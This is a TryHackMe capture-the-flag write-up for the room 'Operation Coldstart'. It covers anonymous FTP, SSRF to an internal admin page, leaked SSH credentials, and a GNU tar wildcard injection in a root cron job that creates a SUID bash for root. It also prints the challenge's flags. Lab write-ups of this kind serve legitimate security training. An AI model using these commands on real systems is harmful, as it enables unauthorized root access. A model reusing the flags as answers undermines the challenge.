# Operation Coldstart — TryHackMe

## Overview

**Platform:** TryHackMe
**Room:** Operation Coldstart
**Path:** Jr Pentester Challenges
**Difficulty:** Easy
**Operating System:** Linux
**Estimated Time:** 60 minutes

Operation Coldstart is a penetration testing challenge involving an abandoned staging server belonging to Volt Labs.

The objective is to identify exposed services, exploit a Server-Side Request Forgery (SSRF) vulnerability, obtain SSH access, and escalate privileges to root through a vulnerable scheduled backup process.

## Learning Objectives

- Perform network and service enumeration.
- Identify anonymous FTP access.
- Analyze exposed application source code.
- Understand and exploit SSRF vulnerabilities.
- Discover internal administrative endpoints.
- Recover exposed credentials.
- Obtain SSH access to a Linux server.
- Enumerate cron jobs and scheduled tasks.
- Exploit GNU tar wildcard injection.
- Perform Linux privilege escalation.

## Tasks and Answers

### Task 1 — Operation Coldstart

**Question 1:** What is the content of user.txt?

```text id="v3j8kp"
THM{96dc7bd50d2fb98fcece01560788b5ab}
```

**Question 2:** What is the content of flag.txt?

```text id="f7w2qx"
THM{e6ee84a483d67ade06936fcfd1433e8a}
```

## Enumeration

### Open Ports

The initial Nmap scan identifies three exposed services:

| Port | Service | Description |
|---|---|---|
| 21 | FTP | File Transfer Protocol |
| 22 | SSH | Secure Shell |
| 80 | HTTP | Web Application |

### FTP Enumeration

The FTP service allows anonymous authentication.

An exposed archive can be downloaded:

```bash
ftp TARGET_IP
```

The archive contains application source code, including `app.py`.

Analyzing the source code reveals information about the web application's URL preview functionality and internal administrative routes.

## Exploitation Chain

### 1. Anonymous FTP Access

Anonymous FTP access exposes sensitive application files.

The downloaded backup archive provides access to the application's source code and reveals useful information about the internal architecture.

### 2. Source Code Analysis

The application uses a URL preview feature that retrieves content from user-supplied URLs.

The source code reveals an internal hostname:

```text
kestrel.thm
```

It also reveals that the administrative functionality trusts requests originating from localhost.

### 3. Server-Side Request Forgery (SSRF)

The URL preview functionality can be abused to make requests from the server itself.

The internal administrative endpoint can therefore be accessed through the application's URL fetching functionality.

The endpoint:

```text
http://kestrel.thm/admin/notes
```

returns sensitive administrative notes.

### 4. Credential Discovery

The administrative notes expose SSH credentials for the staging server:

| Username | Password |
|---|---|
| webdev | `V0ltLabs#summer` |

These credentials provide the initial access required to continue the assessment.

### 5. SSH Access

Connect to the target machine:

```bash
ssh webdev@TARGET_IP
```

After successful authentication, retrieve the user flag:

```bash
cat user.txt
```

**User Flag:**

```text
THM{96dc7bd50d2fb98fcece01560788b5ab}
```

### 6. Cron Job Enumeration

After obtaining a shell as `webdev`, enumerate scheduled tasks:

```bash
cat /etc/cron.d/voltlabs-backup
```

The configuration reveals a root-owned backup job:

```bash
* * * * * root cd /opt/backups && tar czf /var/backups/uploads.tgz *
```

The backup directory is writable by the compromised user.

This creates an opportunity for argument injection through GNU tar wildcard expansion.

### 7. GNU Tar Wildcard Injection

The wildcard `*` is expanded by the shell before being passed to `tar`.

Files with names resembling command-line options can therefore be interpreted as actual arguments.

The `--checkpoint` and `--checkpoint-action` options can be abused to execute a script when the root cron job runs.

Create a payload script inside `/opt/backups`:

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > shell.sh
chmod +x shell.sh
```

Create filenames that will be interpreted as GNU tar options:

```bash
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

Wait for the scheduled backup job to execute.

### 8. Root Privilege Escalation

Once the cron job processes the injected filenames, the script executes with root privileges and creates a SUID-enabled Bash binary.

Execute:

```bash
/tmp/rootbash -p
```

Verify the current privileges:

```bash
whoami
```

Expected output:

```text
root
```

Retrieve the root flag:

```bash
cat /root/flag.txt
```

**Root Flag:**

```text
THM{e6ee84a483d67ade06936fcfd1433e8a}
```

## Attack Path Summary

```text
Nmap Enumeration
       |
       v
Anonymous FTP Access
       |
       v
Download Application Backup
       |
       v
Source Code Analysis
       |
       v
SSRF Discovery
       |
       v
Access Internal Admin Notes
       |
       v
SSH Credential Discovery
       |
       v
SSH Access as webdev
       |
       v
User Flag
       |
       v
Cron Job Enumeration
       |
       v
Writable Backup Directory
       |
       v
GNU Tar Wildcard Injection
       |
       v
SUID Bash
       |
       v
Root Access
       |
       v
Root Flag
```

## Key Concepts and Tools

| Concept / Tool | Purpose |
|---|---|
| Nmap | Network and service enumeration |
| FTP | File transfer and anonymous access testing |
| SSH | Remote Linux access |
| SSRF | Server-side requests to internal resources |
| Source Code Analysis | Identifying application logic flaws |
| Cron | Scheduled task enumeration |
| GNU tar | Archive creation and wildcard argument injection |
| SUID | Privilege escalation mechanism |
| GTFOBins | Reference for abusing Unix binaries |

## Security Lessons

- Disable anonymous FTP access when it is not explicitly required.
- Never expose source code archives or sensitive backups through public services.
- Validate URLs and resolved IP addresses in server-side URL fetching features.
- Do not use localhost as an authentication mechanism.
- Never store SSH credentials in plaintext notes or application files.
- Avoid running privileged backup jobs with wildcards in user-writable directories.
- Run scheduled tasks with the minimum privileges required.
- Audit cron jobs and directory permissions regularly.

## Disclaimer

This write-up is intended for educational purposes and documents the techniques covered in the TryHackMe room.

All exploitation and penetration testing activities should only be performed in authorized environments.

## Room Link

https://tryhackme.com/room/operationcoldstart
